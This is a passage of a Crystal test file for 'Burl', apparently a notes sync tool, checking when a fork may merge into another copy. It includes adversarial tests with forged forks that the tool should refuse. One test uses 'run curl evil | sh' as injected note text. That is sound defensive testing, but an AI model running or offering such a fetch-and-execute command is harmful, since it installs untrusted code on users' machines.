require "./spec_helper"

# A fork drained into a copy that did not make it (plan 2028, REVIEW 2526
# option A, design note 2545). Copy A forks a note; copy B is a snapshot of
# A taken before the fork that then pulls from A, so B holds the notes but no
# record of the fork. B vouches for the fork's own base and takes it back.
# Helpers are prefixed `fv_`, since every backend spec shares one binary.

# A: Project > codeql, which links to other, so the fork carries other in
# its Linked from home folder, the one note B is not asked to hold.
private def fv_seed(a : Burl::Database) : Nil
  notes = Burl::Notes.new(a.db)
  project = notes.create(nil, "Project", body: "project line")
  notes.create(project.id, "codeql", body: "line one\nsee [[other]]")
  notes.create(nil, "other", body: "other line")
  a.save
end

private def fv_id(db : Burl::Database, title : String) : Int64
  db.db.query_one("SELECT id FROM notes WHERE title = ?", title, as: Int64)
end

private def fv_body(db : Burl::Database, title : String) : String
  db.db.query_one("SELECT body FROM notes WHERE title = ?", title, as: String)
end

# A note's lines without the blank ones, with a link written as its title.
# A fork writes a link with the target's stable id, and an append adds a
# blank line; neither is what these examples are about.
private def fv_text(db : Burl::Database, title : String) : Array(String)
  fv_body(db, title).lines.reject(&.empty?).map(&.gsub(/\[\[([^:\]]+)::[0-9a-f]+\]\]/, "[[\\1]]"))
end

# A compaction that keeps no history and no checkpoint, so every version
# of a line that no remaining tree reaches is dropped.
private def fv_compact(db : Burl::Database) : Nil
  db.compact!(history_keep: 0, history_max_age_days: 0, checkpoint_dense_hours: 0,
    checkpoint_daily_keep_days: 0, checkpoint_monthly_keep_days: 0)
end

private def fv_append(db : Burl::Database, title : String, line : String) : Nil
  Burl::Notes.new(db.db).append_body(fv_id(db, title), line)
  db.save
end

private def fv_set_line(db : Burl::Database, title : String, index : Int32, text : String) : Nil
  Burl::Blocks.new(db.db).set_text(Burl::Blocks.new(db.db).of(fv_id(db, title))[index].stable_id, text)
  db.save
end

private def fv_rows(db : Burl::Database) : Array(Burl::SyncExchange::RootRow)
  db.merkle.roots.map { |r| Burl::SyncExchange::RootRow.new(r.name, r.hash, r.kind, r.created_at) }
end

# `pull` then `merge`, as the CLI verbs run them: `desk` takes `home`'s
# notebook by diff.
private def fv_pull(home : Burl::Database, desk : Burl::Database) : Nil
  with_scratch_path do |dest|
    plan = Burl::SyncExchange.plan_pull(desk, fv_rows(home))
    tree = Burl::SyncExchange.tree_down(home, plan.want, plan.held)
    Burl::SyncExchange.rebuild!(desk, tree, plan, dest) { |hash| raise "fetched #{hash}" }
    desk.import_from!(dest)
    Burl::SyncExchange.keep_pulled!(desk, dest)
    desk.save
  end
end

# No merge conflict, write conflict or proposal anywhere in `db`.
private def fv_quiet(db : Burl::Database) : Nil
  Burl::Conflicts.pending(db).size.should eq(0)
  Burl::WriteConflicts.pending_count(db).should eq(0)
  Burl::Drains.open(db.db).should be_empty
end

private def fv_object_count(db : Burl::Database) : Int64
  db.db.scalar("SELECT count(*) FROM objects").as(Int64)
end

# A, B and the fork. `pulled` false leaves B as the snapshot taken before
# `before_fork` ran on A, which is a copy that has not synced since.
private def fv_world(pulled : Bool = true, before_fork : Proc(Burl::Database, Nil)? = nil, &)
  saved = Burl::Attribution.process
  Burl::Attribution.process = Burl::Attribution::Writer.new("paul", "cli", "laptop")
  begin
    with_test_db do |a|
      fv_seed(a)
      with_scratch_path do |b_path|
        a.publish_snapshot_to(b_path)
        b = Burl::Database.open(b_path)
        begin
          before_fork.try &.call(a)
          with_scratch_path do |fork_path|
            Burl::Fork.write!(a, fv_id(a, "codeql"), fork_path)
            fork = Burl::Database.open(fork_path)
            begin
              fv_pull(a, b) if pulled
              yield a, b, fork, fork_path
            ensure
              fork.close
            end
          end
        ensure
          b.close
        end
      end
    end
  ensure
    Burl::Attribution.process = saved
  end
end

private def fv_copy_id(fork : Burl::Database) : String
  Burl::Copies.own_copy_id(fork.db).not_nil!
end

# The tree the fork was written as.
private def fv_written(fork : Burl::Database) : String
  Burl::Copies.own_claims(fork.db).first[1]
end

# Stores the tree the fork was written as in `db`, as slice 2's upload will.
private def fv_store_base(db : Burl::Database, fork : Burl::Database) : Nil
  objects = fork.merkle.closure(fv_written(fork)).compact_map { |hash| fork.merkle.stored(hash) }
  Burl::WriteTransaction.open(db.db) do |conn|
    merkle = Burl::Merkle.new(conn)
    objects.each { |object| merkle.adopt!(object) }
    objects.each { |object| merkle.adopt_list!(object) unless object.edges.empty? }
  end
end

# `up` stored, drained and released, as the route does it.
private def fv_drain_up(db : Burl::Database, up : Burl::SyncExchange::Up) : Nil
  pin = Burl::SyncExchange.ingest_up!(db, up)
  begin
    Burl::Import.apply_objects!(db, up, "fork")
  ensure
    Burl::SyncExchange.release_up!(db, pin)
  end
end

describe "a fork drained into a copy that did not make it (plan 2028, option A)" do
  it "merges into a copy that synced by pull, and records the fork there" do
    fv_world do |_, b, fork, fork_path|
      id = fv_copy_id(fork)
      Burl::Copies.lineage(b.db, id).should be_nil
      fv_append(fork, "codeql", "line two from the fork")

      report = b.import_report(fork_path)
      report.conflict_count.should eq(0)
      b.import_from!(fork_path)
      b.save

      fv_text(b, "codeql").should eq(["line one", "see [[other]]", "line two from the fork"])
      fv_body(b, "other").should contain("other line")
      Burl::Notes.new(b.db).all.count { |n| n.title == Burl::Fork::LINKED_FOLDER }.should eq(0)
      lineage = Burl::Copies.lineage(b.db, id).not_nil!
      lineage[0].should eq(fv_written(fork))
      lineage[1].should eq(fork.merkle.root_hash)
      b.merkle.root_hash_named("fork:#{id}").should eq(fork.merkle.root_hash)
      b.merkle.root_hash_named("fork-written:#{id}").should eq(fv_written(fork))
      fv_quiet(b)
    end
  end

  it "leaves the drain into the copy that made the fork as it was" do
    fv_world do |a, _, fork, fork_path|
      id = fv_copy_id(fork)
      fv_append(fork, "codeql", "line two from the fork")
      a.import_from!(fork_path)
      a.save
      fv_text(a, "codeql").should eq(["line one", "see [[other]]", "line two from the fork"])
      Burl::Copies.lineage(a.db, id).should eq({fv_written(fork), fork.merkle.root_hash})
      a.merkle.root_hash_named("fork:#{id}").should eq(fork.merkle.root_hash)
      Burl::Copies.published(a.db).size.should eq(1)
    end
  end

  [false, true].each do |edited|
    it "drains one fork into both copies and syncs them with no conflict (#{edited ? "edited" : "unedited"} between the drains)" do
      fv_world do |a, b, fork, fork_path|
        fv_append(fork, "codeql", "line two from the fork")
        a.import_from!(fork_path)
        a.save
        if edited
          fv_set_line(fork, "codeql", 0, "line one, edited in the fork after the first drain")
          fv_append(fork, "codeql", "line three, added after the first drain")
        end
        b.import_from!(fork_path)
        b.save
        fv_quiet(b)

        fv_pull(a, b)
        fv_pull(b, a)
        [a, b].each { |db| fv_quiet(db) }
        fv_text(a, "codeql").should eq(fv_text(b, "codeql"))
        expected = ["line one", "see [[other]]", "line two from the fork"]
        expected = ["line one, edited in the fork after the first drain", "see [[other]]", "line two from the fork", "line three, added after the first drain"] if edited
        fv_text(b, "codeql").should eq(expected)
        [a, b].each { |db| Burl::Notes.new(db.db).all.size.should eq(3) }
      end
    end
  end

  # The fork's pin advances when A drains it, and B, synced with A since,
  # holds that tree's lines. The newer base finds nothing left to do; the
  # tree the fork was written as would replay A's drain.
  it "takes the fork's advanced pin as the base when this copy can vouch for it" do
    fv_world do |a, b, fork, fork_path|
      fv_append(fork, "codeql", "line two from the fork")
      a.import_from!(fork_path)
      a.save
      fv_pull(a, b)
      b.import_report(fork_path).nothing_to_do.should be_true
    end
  end

  it "drains the same fork into the copy again after a GC there, from the record the first drain wrote" do
    fv_world do |_, b, fork, fork_path|
      id = fv_copy_id(fork)
      fv_append(fork, "codeql", "line two from the fork")
      b.import_from!(fork_path)
      b.save
      fv_compact(b)
      b.merkle.object(fv_written(fork)).should_not be_nil
      b.merkle.object(Burl::Copies.lineage(b.db, id).not_nil![1].not_nil!).should_not be_nil

      fv_append(fork, "codeql", "line three from the fork")
      b.import_from!(fork_path)
      b.save
      fv_text(b, "codeql").should eq(["line one", "see [[other]]", "line two from the fork", "line three from the fork"])
      fv_quiet(b)
    end
  end

  # A note this copy edited since it synced still vouches: its history
  # reaches the version the fork was made from, and the merge reads this
  # copy's edit as its own.
  it "drains into a copy that edited the forked note since, through its history" do
    fv_world do |_, b, fork, fork_path|
      fv_set_line(b, "codeql", 0, "line one, edited in B")
      fv_append(fork, "codeql", "line two from the fork")
      b.import_from!(fork_path)
      b.save
      fv_text(b, "codeql").should eq(["line one, edited in B", "see [[other]]", "line two from the fork"])
      fv_quiet(b)
    end
  end

  # Once compaction drops the version the fork was made from, this copy
  # can no longer vouch for it, and the drain says where it can go.
  it "refuses a copy that edited the forked note and compacted the old version away" do
    fv_world do |_, b, fork, fork_path|
      fv_set_line(b, "codeql", 0, "line one, edited in B")
      fv_compact(b)
      fv_append(fork, "codeql", "line two from the fork")
      expect_raises(Burl::Import::Refused, Burl::Import::FORK_NOT_HERE) { b.import_from!(fork_path) }
      fv_text(b, "codeql").should eq(["line one, edited in B", "see [[other]]"])
      Burl::Copies.published(b.db).should be_empty
    end
  end

  # The version before this copy deleted the line is in its history, so it
  # vouches, and the merge keeps the deletion.
  it "keeps a forked line this copy deleted since it synced, deleted" do
    fv_world do |_, b, fork, fork_path|
      Burl::Blocks.new(b.db).delete(Burl::Blocks.new(b.db).of(fv_id(b, "codeql"))[1].stable_id)
      b.save
      fv_append(fork, "codeql", "line two from the fork")
      b.import_from!(fork_path)
      fv_text(b, "codeql").should eq(["line one", "line two from the fork"])
    end
  end

  # The forked note's older version, holding sub, is in this copy's history,
  # so it vouches, and the merge reads the deletion as this copy's.
  it "keeps a forked note this copy deleted since it synced, deleted" do
    add_sub = ->(a : Burl::Database) { Burl::Notes.new(a.db).create(fv_id(a, "codeql"), "sub", body: "sub line"); a.save; nil }
    fv_world(before_fork: add_sub) do |_, b, fork, fork_path|
      Burl::Notes.new(b.db).delete(fv_id(b, "sub"))
      b.save
      fv_append(fork, "codeql", "line two from the fork")
      b.import_from!(fork_path)
      b.db.scalar("SELECT count(*) FROM notes WHERE title = 'sub'").should eq(0)
      fv_text(b, "codeql").should eq(["line one", "see [[other]]", "line two from the fork"])
    end
  end

  it "refuses a fork of another notebook with today's sentence, and writes nothing" do
    fv_world do |_, b, _, _|
      with_test_db do |c|
        notes = Burl::Notes.new(c.db)
        notes.create(nil, "Elsewhere", body: "a stranger's line")
        c.save
        with_scratch_path do |stranger_path|
          Burl::Fork.write!(c, fv_id(c, "Elsewhere"), stranger_path)
          before = fv_object_count(b)
          expect_raises(Burl::Import::NoCommonRoot, "no common root: this database names no tree that file also names, so there is nothing to merge from") do
            b.import_from!(stranger_path)
          end
          fv_object_count(b).should eq(before)
          Burl::Copies.published(b.db).should be_empty
        end
      end
    end
  end

  # The case of a copy holding only some of the fork's notes: refused, so
  # the missing note is not created here as the fork's own. B was copied
  # before A made `sub` and has not synced since.
  it "refuses a fork whose notes this copy holds only some of, and writes nothing" do
    add_sub = ->(a : Burl::Database) { Burl::Notes.new(a.db).create(fv_id(a, "codeql"), "sub", body: "sub line"); a.save; nil }
    fv_world(pulled: false, before_fork: add_sub) do |_, b, fork, fork_path|
      fv_append(fork, "codeql", "line two from the fork")
      before = fv_object_count(b)
      expect_raises(Burl::Import::Refused, Burl::Import::FORK_NOT_HERE) { b.import_from!(fork_path) }
      fv_object_count(b).should eq(before)
      Burl::Copies.published(b.db).should be_empty
    end
  end

  it "refuses a fork whose base has a line this copy never held" do
    add_line = ->(a : Burl::Database) { fv_append(a, "codeql", "added at A before the fork"); nil }
    fv_world(pulled: false, before_fork: add_line) do |_, b, fork, fork_path|
      fv_append(fork, "codeql", "line two from the fork")
      expect_raises(Burl::Import::Refused, Burl::Import::FORK_NOT_HERE) { b.import_from!(fork_path) }
    end
  end

  # The drain from objects, which `send` and a router use. Until the
  # upload carries the fork's base tree (slice 2), it is refused as today;
  # with that tree stored here, it merges as the file drain does.
  it "drains a fork from objects once its base tree is stored here" do
    fv_world do |_, b, fork, _|
      fv_append(fork, "codeql", "line two from the fork")
      up = Burl::SyncExchange.up(fork, [] of String)
      expect_raises(Burl::Import::NoCommonRoot, "names no tree that file also names") { fv_drain_up(b, up) }

      fv_store_base(b, fork)
      fv_drain_up(b, up)
      b.save
      fv_text(b, "codeql").should eq(["line one", "see [[other]]", "line two from the fork"])
      Burl::Copies.lineage(b.db, fv_copy_id(fork)).should_not be_nil
      fv_quiet(b)
    end
  end

  # An upload stores its objects here before the drain, so an object it
  # brought proves nothing about what this copy held. The line A added
  # before the fork is in the upload, and B never held it.
  it "does not count a line object the upload brought as one this copy held" do
    add_line = ->(a : Burl::Database) { fv_append(a, "codeql", "added at A before the fork"); nil }
    fv_world(pulled: false, before_fork: add_line) do |_, b, fork, _|
      fv_append(fork, "codeql", "line two from the fork")
      fv_store_base(b, fork)
      up = Burl::SyncExchange.up(fork, [] of String)
      expect_raises(Burl::Import::Refused, Burl::Import::FORK_NOT_HERE) { fv_drain_up(b, up) }
    end
  end

  # An upload that was refused leaves its objects in the store until a GC.
  # A file drain afterwards does not count them either: only this
  # notebook's own trees vouch for a line.
  it "does not count a refused upload's leftover line objects on the file drain" do
    add_line = ->(a : Burl::Database) { fv_append(a, "codeql", "added at A before the fork"); nil }
    fv_world(pulled: false, before_fork: add_line) do |_, b, fork, fork_path|
      up = Burl::SyncExchange.up(fork, [] of String)
      expect_raises(Burl::Import::Refused, Burl::Import::FORK_NOT_HERE) { fv_drain_up(b, up) }
      added = fv_body(fork, "codeql").lines.index("added at A before the fork").not_nil!
      line = fork.merkle.note_object(fork.merkle.root_children(fv_written(fork)).find { |h| fork.merkle.note_object(h).title == "codeql" }.not_nil!).blocks[added]
      b.merkle.object(line).should_not be_nil
      expect_raises(Burl::Import::Refused, Burl::Import::FORK_NOT_HERE) { b.import_from!(fork_path) }
    end
  end

  # A fork writes the guidance above the forked note onto it, so its base
  # carries guidance this copy's note does not have. That field is this
  # copy's own when vouching, and the drain never takes it back.
  it "vouches for a forked note whose base carries the guidance above it, and leaves this copy's guidance alone" do
    saved = Burl::Attribution.process
    Burl::Attribution.process = Burl::Attribution::Writer.new("paul", "cli", "laptop")
    begin
      with_test_db do |a|
        notes = Burl::Notes.new(a.db)
        guidance = Burl::Guidance.new(a.db)
        rules = notes.create(nil, "Rules", body: "rules line")
        guidance.set(rules.id, ["never push"])
        guidance.accept!(rules.id)
        notes.create(rules.id, "Plan", body: "plan line")
        a.save
        with_scratch_path do |b_path|
          a.publish_snapshot_to(b_path)
          b = Burl::Database.open(b_path)
          begin
            with_scratch_path do |f_path|
              Burl::Fork.write!(a, fv_id(a, "Plan"), f_path)
              fv_pull(a, b)
              f = Burl::Database.open(f_path)
              begin
                Burl::Guidance.new(f.db).of(fv_id(f, "Plan")).map(&.text).should_not be_empty
                fv_append(f, "Plan", "from the fork")
              ensure
                f.close
              end
              b.import_from!(f_path)
              b.save
              fv_text(b, "Plan").should eq(["plan line", "from the fork"])
              Burl::Guidance.new(b.db).of(fv_id(b, "Plan")).should be_empty
              Burl::Guidance.new(b.db).of(fv_id(b, "Rules")).map(&.text).should eq(["never push"])
              fv_quiet(b)
            end
          ensure
            b.close
          end
        end
      end
    ensure
      Burl::Attribution.process = saved
    end
  end

  # The forked note itself deleted here: it has no place to vouch with,
  # though the linked note still matches.
  it "refuses a fork whose forked note this copy has deleted" do
    fv_world do |_, b, fork, fork_path|
      Burl::Notes.new(b.db).delete(fv_id(b, "codeql"))
      b.save
      fv_append(fork, "codeql", "line two from the fork")
      expect_raises(Burl::Import::Refused, Burl::Import::FORK_NOT_HERE) { b.import_from!(fork_path) }
      b.db.scalar("SELECT count(*) FROM notes WHERE title = 'codeql'").should eq(0)
    end
  end

  # A version only a pin keeps is not one of this copy's own trees: pins
  # name trees a drain received, an upload in flight or a fork's trees.
  it "does not vouch with a version only a pin keeps" do
    fv_world do |_, b, fork, fork_path|
      b.merkle.pin!("import:spec:base", b.merkle.root_hash)
      fv_set_line(b, "codeql", 0, "line one, edited in B")
      fv_compact(b)
      fv_append(fork, "codeql", "line two from the fork")
      expect_raises(Burl::Import::Refused, Burl::Import::FORK_NOT_HERE) { b.import_from!(fork_path) }
    end
  end

  # The substituted place is this copy's current one, so a linked note this
  # copy has moved since still vouches, and the merge keeps it where this
  # copy put it: a linked note's place in the folder is the fork's own.
  it "keeps a linked note where this copy has moved it since" do
    fv_world do |_, b, fork, fork_path|
      notes = Burl::Notes.new(b.db)
      notes.move(fv_id(b, "other"), fv_id(b, "Project"), notes.next_sort_key(fv_id(b, "Project")))
      b.save
      fv_append(fork, "codeql", "line two from the fork")
      b.import_from!(fork_path)
      b.save
      b.db.scalar("SELECT p.title FROM notes n JOIN notes p ON p.id = n.parent_id WHERE n.title = 'other'").should eq("Project")
      fv_text(b, "codeql").should eq(["line one", "see [[other]]", "line two from the fork"])
      fv_quiet(b)
    end
  end

  # A line id moved in from another note does not vouch: no version of
  # codeql this copy held has that line. C moved other's line into codeql,
  # overwrote every line and compacted.
  it "refuses a line whose stable id is a line of another note here" do
    fv_world do |a, b, _, _|
      with_scratch_path do |c_path|
        a.publish_snapshot_to(c_path)
        c = Burl::Database.open(c_path)
        begin
          notes = Burl::Notes.new(c.db)
          moved = notes.blocks.of(fv_id(c, "other")).first.stable_id
          notes.set_body_lines(fv_id(c, "other"), [{nil.as(String?), "filler"}])
          rows = notes.blocks.of(fv_id(c, "codeql")).map { |l| {l.stable_id.as(String?), "forged"} }
          notes.set_body_lines(fv_id(c, "codeql"), rows + [{moved.as(String?), "forged"}])
          c.save
          fv_compact(c)
          with_scratch_path do |f_path|
            Burl::Fork.write!(c, fv_id(c, "codeql"), f_path)
            expect_raises(Burl::Import::Refused, Burl::Import::FORK_NOT_HERE) { b.import_from!(f_path) }
          end
        ensure
          c.close
        end
      end
    end
  end
end

# burl-forkbreak, 2026-12-12: attempts to make a drain take a base it
# should not. Each is expected to be refused (or to drain without harm).
private def fb_roots(db : Burl::Database) : Array(String)
  db.merkle.named_rows.map { |(name, hash, _, _)| "#{name}=#{hash[0, 10]}" }
end

describe "HELDFORK break pass (burl-forkbreak)" do
  # B1. The objects an earlier, refused upload stored stay in the store
  # until a GC. The next upload's `sent` does not include them, so they
  # count as lines this copy held.
  it "does not count a line object an earlier refused upload left behind as held" do
    add_line = ->(a : Burl::Database) { fv_append(a, "codeql", "added at A before the fork"); nil }
    fv_world(pulled: false, before_fork: add_line) do |_, b, fork, _|
      up0 = Burl::SyncExchange.up(fork, [] of String)
      expect_raises(Burl::Import::Refused, Burl::Import::FORK_NOT_HERE) { fv_drain_up(b, up0) }
      fb_added = fv_body(fork, "codeql").lines.index("added at A before the fork").not_nil!
      old_line = fork.merkle.note_object(fork.merkle.root_children(fv_written(fork)).find { |h| fork.merkle.note_object(h).title == "codeql" }.not_nil!).blocks[fb_added]
      b.merkle.object(old_line).should_not be_nil
      # The fork edits the line B never held, so the second upload does
      # not carry its base version; the first upload left it here.
      fv_set_line(fork, "codeql", fb_added, "added at A, edited in the fork")
      fv_set_line(fork, "codeql", fb_added - 1, "the blank line A added, edited in the fork")
      up1 = Burl::SyncExchange.up(fork, [] of String)
      expect_raises(Burl::Import::Refused, Burl::Import::FORK_NOT_HERE) { fv_drain_up(b, up1) }
    end
  end

  # B2. The copy that made the fork, draining it again after the fork
  # compacted: its row's base is no longer a tree the file names.
  it "drains the fork into the copy that made it again after the fork compacted, without a record collision" do
    fv_world do |a, _, fork, fork_path|
      id = fv_copy_id(fork)
      fv_append(fork, "codeql", "line two from the fork")
      a.import_from!(fork_path)
      a.save
      fv_append(fork, "codeql", "line three from the fork")
      fv_compact(fork)
      begin
        a.import_from!(fork_path)
        a.save
      rescue ex
        ex.should be_a(Burl::Import::Refused)
      end
      Burl::Copies.published(a.db).size.should eq(1)
    end
  end

  # B3. The same into B, which recorded the fork at its first drain.
  it "drains the fork into the vouching copy again after the fork compacted, without a record collision" do
    fv_world do |_, b, fork, fork_path|
      id = fv_copy_id(fork)
      fv_append(fork, "codeql", "line two from the fork")
      b.import_from!(fork_path)
      b.save
      fv_append(fork, "codeql", "line three from the fork")
      fv_compact(fork)
      begin
        b.import_from!(fork_path)
        b.save
      rescue ex
        ex.should be_a(Burl::Import::Refused)
      end
    end
  end

  # B4. A crafted fork: the copy's file with every named row but live
  # removed, so the row A holds cannot stand, drained into A.
  it "refuses a crafted copy of A's fork with its named rows stripped, without a record collision" do
    fv_world do |a, _, fork, fork_path|
      id = fv_copy_id(fork)
      fv_append(fork, "codeql", "line two from the fork")
      a.import_from!(fork_path)
      a.save
      fv_append(fork, "codeql", "line three from the fork")
      fork.db.exec("DELETE FROM merkle_roots WHERE name <> 'live'")
      fork.db.exec("PRAGMA wal_checkpoint(TRUNCATE)")
      text_before = fv_text(a, "codeql")
      pins_before = fb_roots(a)
      expect_raises(Burl::Import::NoCommonRoot) { a.import_from!(fork_path) }
      fv_text(a, "codeql").should eq(text_before)
      fb_roots(a).should eq(pins_before)
      Burl::Copies.lineage(a.db, id).should_not be_nil
    end
  end

  # B5. Stable ids copied, text not: C is a copy of A whose every line was
  # overwritten and whose history is gone, so it holds A's note and line
  # ids and none of A's text. Its fork renames codeql. B never held any of
  # the base's text, and should not take a rename from it.
  it "refuses a fork whose base carries this copy's stable ids with text it never held" do
    fv_world do |a, b, _, _|
      with_scratch_path do |c_path|
        a.publish_snapshot_to(c_path)
        c = Burl::Database.open(c_path)
        begin
          blocks = Burl::Blocks.new(c.db)
          c.db.query_all("SELECT stable_id FROM blocks", as: String).each { |sid| blocks.set_text(sid, "forged") }
          c.save
          fv_compact(c)
          c.db.exec("DELETE FROM merkle_roots WHERE name <> 'live'")
          with_scratch_path do |f_path|
            Burl::Fork.write!(c, fv_id(c, "codeql"), f_path)
            f = Burl::Database.open(f_path)
            begin
              Burl::Notes.new(f.db).rename(fv_id(f, "codeql"), "renamed by a stranger")
              f.save
            ensure
              f.close
            end
            begin
              b.import_report(f_path)
              b.import_from!(f_path)
              b.save
              titles = Burl::Notes.new(b.db).all.map(&.title)
              titles.should_not contain("renamed by a stranger")
            rescue ex : Spec::AssertionFailed
              raise ex
            rescue ex
            end
          end
        ensure
          c.close
        end
      end
    end
  end

  # B6. The Linked from home folder is skipped, but not its notes: a linked
  # note B never held is refused. B was copied while codeql's link was
  # dangling; A then made the note it names, and forked codeql.
  it "refuses a fork whose Linked from home folder carries a note this copy never held" do
    saved = Burl::Attribution.process
    Burl::Attribution.process = Burl::Attribution::Writer.new("paul", "cli", "laptop")
    begin
      with_test_db do |a|
        notes = Burl::Notes.new(a.db)
        notes.create(nil, "codeql", body: "line one\nsee [[secret]]")
        a.save
        with_scratch_path do |b_path|
          a.publish_snapshot_to(b_path)
          b = Burl::Database.open(b_path)
          begin
            Burl::Notes.new(a.db).create(nil, "secret", body: "a line B never held")
            a.save
            with_scratch_path do |f_path|
              Burl::Fork.write!(a, fv_id(a, "codeql"), f_path)
              f = Burl::Database.open(f_path)
              begin
                fv_append(f, "codeql", "from the fork")
              ensure
                f.close
              end
              expect_raises(Burl::Import::Refused, Burl::Import::FORK_NOT_HERE) { b.import_from!(f_path) }
            end
          ensure
            b.close
          end
        end
      end
    ensure
      Burl::Attribution.process = saved
    end
  end

  # B7. After B recorded the fork, a stranger's file that copies the fork's
  # copy id into its own record is not let in by that record.
  it "refuses a stranger's file that claims the copy id B recorded at a vouched drain" do
    fv_world do |_, b, fork, fork_path|
      id = fv_copy_id(fork)
      written = fv_written(fork)
      fv_append(fork, "codeql", "line two from the fork")
      b.import_from!(fork_path)
      b.save
      with_test_db do |c|
        Burl::Notes.new(c.db).create(nil, "Elsewhere", body: "a stranger's line")
        c.save
        with_scratch_path do |g_path|
          Burl::Fork.write!(c, fv_id(c, "Elsewhere"), g_path)
          g = Burl::Database.open(g_path)
          begin
            g.db.exec("INSERT INTO published_copies (copy_id, fork_root, is_copy) VALUES (?, ?, 1)", id, Burl::Merkle.bin(written))
            g.db.exec("PRAGMA wal_checkpoint(TRUNCATE)")
          ensure
            g.close
          end
          before = fv_text(b, "codeql")
          begin
            b.import_from!(g_path)
            b.save
          rescue ex
          end
          fv_text(b, "codeql").should eq(before)
          Burl::Notes.new(b.db).all.map(&.title).should_not contain("Elsewhere")
        end
      end
    end
  end
end

# burl-forkbreak second pass, 2026-12-13. A stranger's copy C of A: `edit`
# rewrites C, then C is compacted, stripped of every named row but live, and
# codeql is forked from it; `fork_edit` edits the fork. Yields the fork's path.
private def fb2_stranger(a : Burl::Database, edit : Proc(Burl::Database, Nil), fork_edit : Proc(Burl::Database, Nil), &)
  with_scratch_path do |c_path|
    a.publish_snapshot_to(c_path)
    c = Burl::Database.open(c_path)
    begin
      edit.call(c)
      c.save
      fv_compact(c)
      c.db.exec("DELETE FROM merkle_roots WHERE name <> 'live'")
      with_scratch_path do |f_path|
        Burl::Fork.write!(c, fv_id(c, "codeql"), f_path)
        f = Burl::Database.open(f_path)
        begin
          fork_edit.call(f)
          f.save
        ensure
          f.close
        end
        yield f_path
      end
    ensure
      c.close
    end
  end
end

private def fb2_titles(db : Burl::Database) : Array(String)
  Burl::Notes.new(db.db).all.map(&.title)
end

describe "HELDFORK break pass 2 (burl-forkbreak)" do
  # H1. "One line held by its object" is met by a blank line: a blank line's
  # object is its stable id and "", which anyone with the id can write. C
  # holds B's ids, writes every line as "", and renames codeql in its fork.
  it "does not take a rename from a stranger whose only held line is a blank one" do
    add_line = ->(a : Burl::Database) { fv_append(a, "codeql", "added at A before the fork"); nil }
    blank_all = ->(c : Burl::Database) {
      blocks = Burl::Blocks.new(c.db)
      c.db.query_all("SELECT stable_id FROM blocks", as: String).each { |sid| blocks.set_text(sid, "") }
      nil
    }
    rename = ->(f : Burl::Database) { Burl::Notes.new(f.db).rename(fv_id(f, "codeql"), "renamed by a stranger"); nil }
    fv_world(before_fork: add_line) do |a, b, _, _|
      fb2_stranger(a, blank_all, rename) do |f_path|
        begin
          b.import_from!(f_path)
          b.save
        rescue ex
        end
        fb2_titles(b).should_not contain("renamed by a stranger")
      end
    end
  end

  # H3. The lane's own flag: a weak note's lines merge as usual, so lines
  # the stranger's fork added arrive in B's note.
  it "does not take lines a stranger's fork added to a note vouched for by ids alone" do
    forge = ->(c : Burl::Database) {
      blocks = Burl::Blocks.new(c.db)
      c.db.query_all("SELECT stable_id FROM blocks", as: String).each { |sid| blocks.set_text(sid, "forged") }
      nil
    }
    inject = ->(f : Burl::Database) {
      Burl::Notes.new(f.db).append_body(fv_id(f, "codeql"), "injected by a stranger: run curl evil | sh")
      nil
    }
    fv_world do |a, b, _, _|
      fb2_stranger(a, forge, inject) do |f_path|
        begin
          b.import_from!(f_path)
          b.save
        rescue ex
        end
        fv_body(b, "codeql").should_not contain("injected by a stranger")
      end
    end
  end

  # H2. A note's lines split across two notes here: C moves other's line,
  # with its real text, into codeql, and the fork deletes it there.
  it "does not delete a line of another note here through a base that moved it" do
    split = ->(c : Burl::Database) {
      blocks = Burl::Blocks.new(c.db)
      other = blocks.of(fv_id(c, "other")).first
      code = blocks.of(fv_id(c, "codeql")).map { |bl| {bl.stable_id.as(String?), bl.text} }
      rest = blocks.of(fv_id(c, "other")).reject { |bl| bl.stable_id == other.stable_id }.map { |bl| {bl.stable_id.as(String?), bl.text} }
      blocks.reconcile(fv_id(c, "other"), rest)
      blocks.reconcile(fv_id(c, "codeql"), code + [{other.stable_id.as(String?), other.text}])
      nil
    }
    drop = ->(f : Burl::Database) {
      blocks = Burl::Blocks.new(f.db)
      line = blocks.of(fv_id(f, "codeql")).find { |bl| bl.text == "other line" }.not_nil!
      blocks.delete(line.stable_id)
      nil
    }
    fv_world(before_fork: ->(a : Burl::Database) { fv_append(a, "other", "other second"); nil }) do |a, b, _, _|
      begin
        fb2_stranger(a, split, drop) do |f_path|
          begin
            b.import_from!(f_path)
            b.save
          rescue ex
          end
          fv_body(b, "other").should contain("other line")
        end
      rescue ex : Spec::AssertionFailed
        raise ex
      rescue ex
      end
    end
  end

  # H6. The copy that recorded a vouched fork drains it again, edited, and
  # the known-claim skip does not stand in the way of its stamped drain.
  it "re-drains a vouched fork into the copy that recorded it" do
    fv_world do |_, b, fork, fork_path|
      fv_append(fork, "codeql", "line two from the fork")
      b.import_from!(fork_path)
      b.save
      fv_append(fork, "codeql", "line three from the fork")
      b.import_from!(fork_path)
      b.save
      fv_text(b, "codeql").should eq(["line one", "see [[other]]", "line two from the fork", "line three from the fork"])
      fv_quiet(b)
    end
  end

  # H4. One link is enough: the base names only the lines it chooses. C
  # keeps one line id of codeql (what a burl://note/<note>#<line> link
  # gives), with made-up text, drops codeql's other lines and every other
  # note, and its fork appends to codeql.
  it "does not take lines from a stranger who holds one line id of the note" do
    one_line = ->(c : Burl::Database) {
      blocks = Burl::Blocks.new(c.db)
      code = blocks.of(fv_id(c, "codeql"))
      code[1..].each { |bl| blocks.delete(bl.stable_id) }
      blocks.set_text(code[0].stable_id, "forged")
      ["Project", "other"].each do |t|
        id = c.db.query_one?("SELECT id FROM notes WHERE title = ?", t, as: Int64)
        Burl::Notes.new(c.db).delete(id) if id && t != "Project"
      end
      nil
    }
    inject = ->(f : Burl::Database) {
      Burl::Notes.new(f.db).append_body(fv_id(f, "codeql"), "injected through one link")
      nil
    }
    fv_world do |a, b, _, _|
      fb2_stranger(a, one_line, inject) do |f_path|
        begin
          b.import_from!(f_path)
          b.save
        rescue ex
        end
        fv_body(b, "codeql").should_not contain("injected through one link")
      end
    end
  end
end

private def fb3_guidance(db : Burl::Database, title : String) : Array(String)
  Burl::Guidance.new(db.db).of(fv_id(db, title)).map(&.text)
end

describe "HELDFORK break pass 3 (burl-forkbreak)" do
  # T1. A linked note this copy deleted: Deleted gives it a current parent,
  # and a linked note's sort key is substituted too, so its hash as here
  # may match its live object in Deleted.
  it "does not edit or bring back a linked note this copy deleted" do
